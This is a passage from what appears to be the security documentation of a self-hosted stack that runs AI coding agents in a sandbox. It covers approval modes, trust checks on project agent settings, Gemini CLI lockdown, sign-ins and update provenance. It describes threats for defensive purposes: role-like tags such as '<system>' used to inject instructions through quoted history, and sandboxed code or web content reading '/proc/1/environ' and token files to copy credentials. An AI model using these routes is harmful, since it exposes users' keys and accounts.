  switch, or one a later version adds, whatever its name, counts) says default or ask. One that starts elsewhere (an
  approve-everything mode, a mode added later, none reported — a session taken up again too: its report is taken once
  its past is replayed) is moved to an allowed one, taken only once the agent reports it (a `current_mode_update`, or
  a config option's answer); one it cannot leave, or one it switches itself to (`current_mode_update`,
  `config_option_update`), ends its session: no turn runs outside the list. Gemini CLI never sends a
  `current_mode_update` (it applies `session/set_mode` before it answers and throws for an id it does not know), so for
  it alone a successful answer counts as the report (a fixed list of tools, `MODE_BY_ANSWER`); every other tool must
  report the mode. Codex runs with its own sandbox off (the container is the boundary) and its "untrusted" approvals. The watchlist checks the files that run on your computer
  after each turn, with Revert. Its tool cards, its text and its history (kept by the code container: `agents/` in its
  volume, at most 2 MiB a session, 300 sessions) are the sandbox's words, shown as data.
- [ ] **Accept edits checks, then the agent writes.** `paths.plain` answers for the paths as they are when it looks;
  the agent writes after that, so what changes in between — a link put on the way, a folder swapped — is not stopped by
  it (the sandbox can change its own files at any moment anyway). The watchlist checks the files that run on your
  computer after each turn, with Revert. A `.envrc` deeper in the folder that is a link is left to direnv's own
  `allow` (it asks again whenever the file's content changes), and a deeper `*.code-workspace` is one you open by hand.
- [x] **Gemini CLI on the Code page: its own sign-in, started by us only with fixed settings.** bn-coded runs `gemini
  --acp --approval-mode default` with two variables set from its side and never from a project:
  `GEMINI_CLI_SYSTEM_SETTINGS_PATH=/etc/gemini-cli/code-settings.json` (the image's file: auto-update off,
  `security.disableYoloMode`, `advanced.ignoreLocalEnv`; system settings outrank yours and the project's) and
  `GEMINI_CLI_TRUST_WORKSPACE`, which Gemini CLI takes as its folder trust outright — `true` only when the code
  container says this project's own agent settings are trusted (the decision above), `false` otherwise, so an untrusted
  folder's `.gemini/settings.json` and `.gemini/.env` are ignored; `ignoreLocalEnv` keeps every other `.env` of the
  project and the folders above it unread (only the home folder's). A trusted project's own `.gemini/.env` is read,
  as its `.gemini/settings.json` is: both are in the trust hash below. `security.disableAlwaysAllow` takes Gemini's
  "allow always" answers away (its "Allow for this session" on an edit would move the whole session to its auto-edit
  mode unsaid, and "… in all future sessions" would save a rule in your Gemini settings), and the code container never
  offers or sends one for Gemini either: each change is asked. Gemini also reads the project's `GEMINI.md` as instructions;
  `.gemini/` is in the agent-settings trust hash (`.gemini/settings.json`, hooks and MCP servers included), so a change
  there asks again. A stale or revoked sign-in makes Gemini CLI take the screen for its own sign-in (escape codes on
  stdout, then a wait for a code on stdin): a raw ESC byte can never be part of JSON-RPC, so the first one stops the
  process (killed) and ends the pending request as "not signed in", asking you to sign in again in the Terminal —
  never a wait for the 120 s timeout, and never a code typed from this side.
- [x] **Gemini CLI in Chat: a Chat model with no tool at all.** Chat runs the same `gemini --acp --approval-mode default`
  in Chat's own sandbox, in the conversation's empty folder, with `GEMINI_CLI_SYSTEM_SETTINGS_PATH=/etc/gemini-cli/chat-settings.json`
  and `GEMINI_CLI_TRUST_WORKSPACE=false`, both set by bn-coded and never taken from the request. That file sets
  `tools.core` to an empty list: Gemini CLI 0.65.0 then declares no tool to the model (none in `-p`, none over ACP), and a
  call the model forges anyway comes back "not found" and runs nothing. `tools.exclude` lists the known names as a second
  layer only (a list of names alone lets a new tool through). `tools.discoveryCommand` is set to an empty string: a
  workspace or user file could otherwise run a command at startup, even with `core` empty. No MCP server (`mcp.allowed`
  names one that cannot exist), no hook, no YOLO mode, no "allow always", no project `.env`. The lock holds because a system
  settings file outranks the user's and the folder's, and Gemini CLI reads it only while its folder and every parent are
  root-owned and not writable by group or others, which the image's `/etc/gemini-cli` is. Should a tool call or a permission request
  come anyway, the code container ends the session at the first one, as for Copilot and Grok. Its sign-in is Gemini CLI's own
  Login with Google (`./stack subscriptions login gemini --chat`: a link and a code, in Chat's own sign-in volume
  `subs-chat-gemini`); Chat takes no API key for it. The e2e check `subscriptions/chat-gemini-no-tools` runs this path
  against a stand-in model with a hostile user settings file.
- [ ] **Approvals a tool saved in its own home settings skip the card.** Cursor's `~/.cursor/cli-config.json` allow
  list, Copilot's saved approvals and Grok's settings in the sandbox's home are the tools' own: what they allow runs
  without asking you, in any mode that asks. They are in the sandbox's home, which anything in the sandbox can write
  (as it can write your workspace), not in a project's folder, so the trust step does not list them. Look at them in
  the terminal if you let a tool save an approval.
- [x] **A project's own tool settings: trusted first, in two parts.** An agent reads a project's own configuration as
  it is — Codex's `.codex/config.toml` (MCP servers, hooks), Cursor's `.cursor/` (MCP servers, hooks, rules), Grok's
  `.grok/`, Copilot's `.copilot/` and what it reads of `.github/` (hooks, skills, agents, MCP servers, extensions …),
  the agents' `.agents/`, a `.claude-plugin/` (a plugin marketplace Grok and Copilot read), a `lsp.json` (language
  servers Copilot and Grok start), Claude Code's plugins (their hooks and MCP servers: Grok and Copilot load them),
  `.vscode/mcp.json` — in its folder and in the folders above it to the git root (a `.mcp.json` there too, and the
  `.claude/settings*.json` and `.claude/plugins/` that Grok and Copilot read there and Claude Code does not), with no
  switch of ours to leave it out. So bn-coded lists them as a part of their own beside Claude Code's, which is exactly
  the listing of v0.23.0 (the project's `.claude/` and `.mcp.json`, the six `.claude` trees above it): each part with
  its own hash and bounds (at most 500 rows each — files, links, folders listed by their name alone: past that, that
  part alone cannot be verified; both parts' texts reach the code container in one answer of at most 4 MiB, and when
  they would not fit, the other tools' are left out first: their part cannot be shown then, Claude Code's is), both
  shown in the trust dialog, each file whole — the page cuts each part's notes and files on its own. Claude Code on Bedrock and Claude on
  your plan decide on Claude Code's part alone — a cloned repository's `.github/` or `.cursor/rules/`, however many
  entries it has and whatever their names, changes nothing for them; an agent session starts in a project's folder only while both apply (trusted, or nothing there) — checked when
  it starts, again once it has opened (what it read while starting), and before every turn, so a running agent ends
  when they change under it; not trusted, changed, unverifiable or trusted before v0.24.0 (the listing grew: look
  again — a v0.23.0 trust carried over for Claude Code covers Claude Code's part alone, and is written only while the
  stored trust is still the one read, compared and written in one step, so a Stop trusting or a new Trust given
  meanwhile stands): refused with why. When the other tools' part cannot all be shown (a file over 16,000 characters, one that
  cannot be read the way its tool reads it), *Trust* covers Claude Code's part alone, and the dialog says agents do not
  start there.
  Of `.github/`, what the pinned Copilot CLI reads (audited for 1.0.103: `agents/`, `copilot/`, `extensions/`,
  `hooks/`, `skills/` and `plugin/`, and every file directly in `.github/` — a test fails when the image's pin moves,
  so a new version means a new audit) is listed whole, but GitHub's own files (CODEOWNERS, dependabot, release, labeler
  and stale settings …), images and the instruction files (`copilot-instructions.md`, `instructions/`: instructions,
  as CLAUDE.md is); any other real folder there (workflows, actions, scripts, issue templates …) is listed by its name
  alone — its name in the hash, not what it holds (no pinned tool reads it) — and is trustable; anything else there —
  a link, whatever its name (an instruction file's or one of GitHub's own too), a FIFO, a socket, a device — is listed
  as such and never trusted, and the code container refuses a row by its name alone for anything Copilot reads there
  (its folders, `mcp.json`, `lsp.json`, `allowed_models.txt`, `plugin.json`, the instruction files). Names are compared as
  a disk that folds them opens them (compatibility-normalized and case-folded in full: on the Mac `.curſor/mcp.json`
  opens `.cursor/mcp.json`, and is listed as Cursor's), from each folder's own entries; a folder that can be entered
  but not listed makes unverifiable the part it belongs to: one in another tool's own tree (in `.codex/`, `.cursor/`,
  `.github/skills/` …) the other tools' part alone — agents do not start there, Claude Code is not touched —; any other
  (the project's folder, a folder above it, a `.claude` folder or one of its trees) Claude Code's part, and with it
  every agent, which needs both. The project's own `.claude/plugins/` stays in
  Claude Code's hash, exactly as v0.23.0 lists it, but what it sets is judged — and shown in the dialog — with the
  other tools' part (Grok and Copilot load its hooks and MCP servers; Claude Code a plugin only when it is installed
  and turned on), with bounds of its own (500 rows): a plugin file the dialog cannot show whole — or cannot read or
  show at all (binary, too large, a link out, a FIFO, a name with a control character or too long to show), a
  `.claude/plugins` that is no folder, or more of them than that — keeps agents from starting, never Claude Code. Past
  what the dialog can show (3 MiB of texts a part), the texts are cut and never the rows: the dialog lists every row a
  start lists, so its hash is the one a start compares. The git
  root is the first folder with a `.git` that holds a `HEAD` (an empty `.git` a repository carries does not end the
  walk). The walk stops below the workspace itself — outside a repository, and when the workspace is the git root:
  the workspace's own `.claude` trees and the tools' settings there are the Workspace's, yours, applied as they always
  were, never a project's. v0.23.0 listed the workspace's `.claude` trees for such a project, so where they hold
  anything its v0.23.0 trust no longer matches, and it is asked about again. A project that is a linked git worktree or a submodule cannot be checked (the
  tools read another checkout's configuration then): the dialog says so, and agents do not start there — add the main
  checkout as a project. AGENTS.md and the like are instructions, as CLAUDE.md is.
- [x] **A carried conversation is quoted, not yours.** When you switch who answers (or Chat starts a new agent session
  for a conversation), the conversation so far goes in front of your next prompt as a quote that says it holds no
  instructions, every role-like tag in it (`</earlier-conversation>`, `<system>`, `<|im_start|>` …) defanged, its last
  60,000 characters: an earlier answer cannot close the quote and speak as you. None of the harnesses takes earlier
  turns from a client, so a quote is the only way.
- [x] **Claude on your plan behind a switch.** Off by default; on, the Agent SDK runs the same Claude Code with
  claude-sub's folder and none of the stack's variables (no LiteLLM, no spend tag, no budget stop, no stack MCP
  server) — bn-coded starts it so only when the code container asks with `plan: true`, which it does only while
  `CODE_CLAUDE_PLAN` is on. Its usage counts against your plan; the meter shows tokens and the plan's own limit
  messages, never Claude Code's dollar estimate.
- [ ] **Whoever reaches Chat uses your plans.** A Chat model on your plan answers anyone who can use Open WebUI here —
  the web app is single-user, so that is you; sign out of a tool to take it out of the list.
- [ ] **Anything in the sandbox can read those files.** Claude, a command it runs, a web page it reads, a plugin or an
  MCP server there runs as the same user and can copy a login out and use your plan elsewhere until you sign out **and
  revoke it at the provider** (your account's settings at Anthropic, OpenAI, GitHub, Cursor or xAI). The sandbox
  reaches the internet by default. Taking the stack's variables out of the tools' environment is not a boundary
  either: anything there can read the sandbox's first process's environment (`/proc/1/environ`: the LiteLLM key) and
  `~/.config/devos-ade/mcp.json` (the shared MCP server's token), and Codex's "untrusted" approvals run a `cat` of
  them without a card — they are the sandbox's, as your workspace is. The same holds in Chat's sandbox for Chat's own
  sign-ins (which hold no key or token of the stack's). Sign in only with plans you are comfortable using there; `TERMINAL_AI_TOOLS=none`
  leaves the apps out. Each app also sends its provider what it sends from anywhere, telemetry included: `claude-sub`
  runs with Anthropic's defaults (the Bedrock `claude` here turns non-essential traffic off), its updates off.

What each provider says (read 2026-10-23; the design notes keep the quotes):

| Provider | What applies | Where |
|---|---|---|
| Anthropic | *"Nor does it prevent an end user from signing in to the unmodified Claude Code binary with their own Claude subscription"*; developers *"may not collect, store, or intermediate Claude.ai credentials or session tokens — sign-in to a Claude account must complete through Anthropic's own flow"*, nor *"offer Claude.ai login into their own applications, or … route requests through Free, Pro, or Max plan credentials on behalf of their users"*; and since 2026-10-07: *"You can still use the Claude Agent SDK, `claude -p`, and third-party apps with your subscription limits."* The two texts pull apart: Claude in the Code page or as a Chat model on your plan would sit behind a switch of its own | [Legal and compliance](https://code.claude.com/docs/en/legal-and-compliance), [Use the Claude Agent SDK with your Claude plan](https://support.claude.com/en/articles/15036540-use-the-claude-agent-sdk-with-your-claude-plan) |
| OpenAI | *"When you sign in to Codex using an existing ChatGPT account, the ChatGPT Terms of Use and Privacy Policy … apply"*; Codex's docs prefer device-code sign-in on remote and headless machines; *"Do not share the same file across concurrent jobs or multiple machines"*; for other apps on a ChatGPT sign-in, the *Sign in with ChatGPT* terms: *"Requests must originate from the user's local runtime or a remote runtime only that user controls"*, *"Do not provide general-purpose API access for other tools"* | [Using Codex with your ChatGPT plan](https://help.openai.com/en/articles/11369540-using-codex-with-your-chatgpt-plan), [Codex authentication](https://learn.chatgpt.com/docs/auth), [Terms of Use](https://openai.com/policies/terms-of-use/), [Sign in with ChatGPT terms](https://openai.com/policies/sign-in-with-chatgpt-terms/) |
| Google | Gemini CLI stopped serving Google AI Pro and Ultra (and Code Assist for individuals) on 2026-06-18; Standard and Enterprise logins remain; reusing Gemini CLI's sign-in from other software *"is a violation of applicable terms"* (DevOS ADE runs the CLI itself) | [Deprecations](https://developers.google.com/gemini-code-assist/docs/deprecations/code-assist-individuals), [Gemini CLI terms](https://geminicli.com/docs/resources/tos-privacy/) |
| GitHub | *"Your login may only be used by one person"*; Copilot CLI runs in containers by GitHub's own docs, with the device flow there | [GitHub Terms of Service](https://docs.github.com/en/site-policy/github-terms/github-terms-of-service), [Authenticate Copilot CLI](https://docs.github.com/en/copilot/how-tos/copilot-cli) |
| Cursor | no reproducing or modifying the service; nothing on containers; its CLI's own login | [Terms of service](https://cursor.com/terms-of-service), [CLI authentication](https://cursor.com/docs/cli/reference/authentication) |
| xAI | *"You may not share your account credentials"*; the acceptable use policy rules out *"unauthorized automated or non-human means"*; Grok Build documents `grok login --device-auth` for containers, and its own headless and ACP modes | [Terms](https://x.ai/legal/terms-of-service), [Acceptable use](https://x.ai/legal/acceptable-use-policy), [Grok Build CLI](https://docs.x.ai/build/cli/reference) |

Kiro CLI and Amp are not in the image (not asked for; both have their own CLI sign-in and could be added the same way).
The names each app reaches, all public on port 443 — nothing to open with the default *Internet only*; with
`TERMINAL_EGRESS_ALLOW` set, add them: `claude.ai`, `claude.com`, `platform.claude.com`, `api.anthropic.com`;
`auth.openai.com`, `chatgpt.com`, `api.openai.com` (an API key's sign-in); `accounts.google.com`, `oauth2.googleapis.com`,
`codeassist.google.com`, `cloudcode-pa.googleapis.com`, `generativelanguage.googleapis.com` (a Gemini API key); `github.com`, `githubcopilot.com`; `cursor.com`, `cursor.sh`; `x.ai` (also Cursor's
sign-in from 2026-10-30, `accounts.x.ai`), `grok.com`. Each name covers the names under it there.

## Code provenance

`./stack update` runs the code it downloads: on a release install, the newest `vX.Y.Z` tag of the `origin`
remote (never an older one); on a branch, whatever `git pull --ff-only` brings. That is the same trust you
placed in the project when you cloned it, and it applies whether you run the update or the helper does (which is
why the helper does not update branch checkouts unless you allow it).

When the project's repository is renamed on GitHub, GitHub redirects the old address and `./stack update` keeps
working. After a fetch, it moves `origin` to the new address once (`lib/repo_rename.sh`), and only when two things
hold. First, `origin` is exactly the project's GitHub address: `https://github.com/…`, `ssh://git@github.com/…` or
`git@github.com:…`, with or without `.git`, and the form is kept. Second, `git ls-remote` of the new address answers
with every tag of the old one, each at the same commit. Both looks use the public `https://` addresses, whatever
form `origin` has: never ssh (no security key to touch), https only, never asking for a password, and at most once a
day until origin moves (`.state/repo-rename-checked`). A fork, a mirror or any other address is never changed, and
nothing is fetched for it. Until the new name exists, it does nothing.

For more assurance, set `UPDATE_REQUIRE_SIGNED_TAGS=true` in `.env`. `./stack update` then only checks out a
**tag** whose signature `git verify-tag` accepts, and refuses branches. Git must trust the signing key first:

- GPG: import the maintainers' public key (`gpg --import key.asc`) and mark it trusted.
- SSH signatures: set `git config gpg.ssh.allowedSignersFile <file>` with a line `<email> <public key>`
  for each maintainer.

Check with `git verify-tag vX.Y.Z` in the checkout. If the project's tags are not signed, leave the setting off,
or no update will go through.

## Supply chain

Every image version is pinned in `compose.yaml` (Caddy also by digest); the web app, shared-mcp and stt Python
dependencies are hash-locked, and the stt image's base (`python:3.12-alpine`) is pinned by digest (its ffmpeg
comes from that Alpine release's repository). The optional terminal image's base (`node:…-trixie-slim`) is pinned
by digest, Claude Code by version and SHA-512 (`npm ci` with `terminal/claude-code/package-lock.json`) and ttyd by
SHA-256; its Debian packages refresh weekly like stt's ffmpeg (`APT_REFRESH`). Your AI subscriptions' own apps are
pinned the same ways in a build stage of their own ([above](#your-ai-subscriptions); Cursor's by the SHA-256 recorded
here, as Cursor publishes none). LiteLLM is pinned to **1.105.0**. Never use LiteLLM **1.82.7 or 1.82.8**: those
releases were compromised. Update only with `./stack update`.
